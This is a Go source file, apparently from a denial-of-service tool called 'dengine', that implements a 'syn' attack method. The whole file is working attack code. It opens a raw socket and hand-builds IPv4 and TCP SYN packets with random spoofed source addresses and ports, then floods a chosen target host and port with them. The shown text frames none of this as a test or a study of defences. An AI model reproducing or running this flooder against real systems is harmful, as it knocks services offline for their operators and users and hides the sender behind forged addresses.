//go:build linux

package methods

import (
	"encoding/binary"
	"errors"
	"fmt"
	"math/rand/v2"
	"net"
	"sync"
	"syscall"

	"dengine/internal/engine"
	"dengine/internal/netutil"
)

func init() {
	engine.Register("syn", true, func() engine.Attacker { return &SYNFlood{} })
}

// SYNFlood sends raw TCP SYN packets with spoofed source addresses. It needs
// root or CAP_NET_RAW.
type SYNFlood struct {
	dst       [4]byte
	srcIP     net.IP
	port      int
	fd        int
	closeOnce sync.Once
}

func (s *SYNFlood) Setup(cfg *engine.Config) error {
	ip := net.ParseIP(netutil.ResolveHost(cfg.Target))
	if ip == nil {
		return fmt.Errorf("cannot resolve target %q", cfg.Target)
	}
	v4 := ip.To4()
	if v4 == nil {
		return errors.New("syn method supports IPv4 targets only")
	}
	copy(s.dst[:], v4)
	s.port = cfg.Port
	if src := cfg.StringOpt("source_ip", ""); src != "" && src != "0.0.0.0" {
		sip := net.ParseIP(src).To4()
		if sip == nil {
			return fmt.Errorf("invalid source_ip %q", src)
		}
		s.srcIP = sip
	}

	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_RAW, syscall.IPPROTO_TCP)
	if err != nil {
		return fmt.Errorf("raw socket failed (needs root or CAP_NET_RAW): %w", err)
	}
	if err := syscall.SetsockoptInt(fd, syscall.IPPROTO_IP, syscall.IP_HDRINCL, 1); err != nil {
		_ = syscall.Close(fd)
		return fmt.Errorf("setsockopt IP_HDRINCL failed: %w", err)
	}
	_ = syscall.SetsockoptInt(fd, syscall.SOL_SOCKET, syscall.SO_SNDBUF, 4<<20)
	s.fd = fd
	return nil
}

func (s *SYNFlood) packet() []byte {
	var src [4]byte
	if s.srcIP != nil {
		copy(src[:], s.srcIP)
	} else {
		src = netutil.RandIPv4()
	}

	pkt := make([]byte, 40)

	// IPv4 header.
	pkt[0] = 0x45
	binary.BigEndian.PutUint16(pkt[2:4], 40)
	binary.BigEndian.PutUint16(pkt[4:6], uint16(rand.IntN(65536)))
	binary.BigEndian.PutUint16(pkt[6:8], 0x4000) // don't fragment
	pkt[8] = 64
	pkt[9] = 6 // TCP
	copy(pkt[12:16], src[:])
	copy(pkt[16:20], s.dst[:])
	binary.BigEndian.PutUint16(pkt[10:12], netutil.Checksum(pkt[0:20]))

	// TCP header: SYN, data offset 5.
	off := 20
	binary.BigEndian.PutUint16(pkt[off:off+2], netutil.RandPort())
	binary.BigEndian.PutUint16(pkt[off+2:off+4], uint16(s.port))
	binary.BigEndian.PutUint32(pkt[off+4:off+8], rand.Uint32())
	pkt[off+12] = 5 << 4
	pkt[off+13] = 0x02
	binary.BigEndian.PutUint16(pkt[off+14:off+16], 64240)

	pseudo := make([]byte, 0, 32)
	pseudo = append(pseudo, src[:]...)
	pseudo = append(pseudo, s.dst[:]...)
	pseudo = append(pseudo, 0, 6, 0, 20)
	pseudo = append(pseudo, pkt[off:off+20]...)
	binary.BigEndian.PutUint16(pkt[off+16:off+18], netutil.Checksum(pseudo))
	return pkt
}

func (s *SYNFlood) Strike(wid int) (int, error) {
	pkt := s.packet()
	sa := &syscall.SockaddrInet4{Port: s.port}
	sa.Addr = s.dst
	if err := syscall.Sendto(s.fd, pkt, 0, sa); err != nil {
		return 0, err
	}
	return len(pkt), nil
}

func (s *SYNFlood) Close() {
	s.closeOnce.Do(func() {
		if s.fd > 0 {
			_ = syscall.Close(s.fd)
		}
	})
}
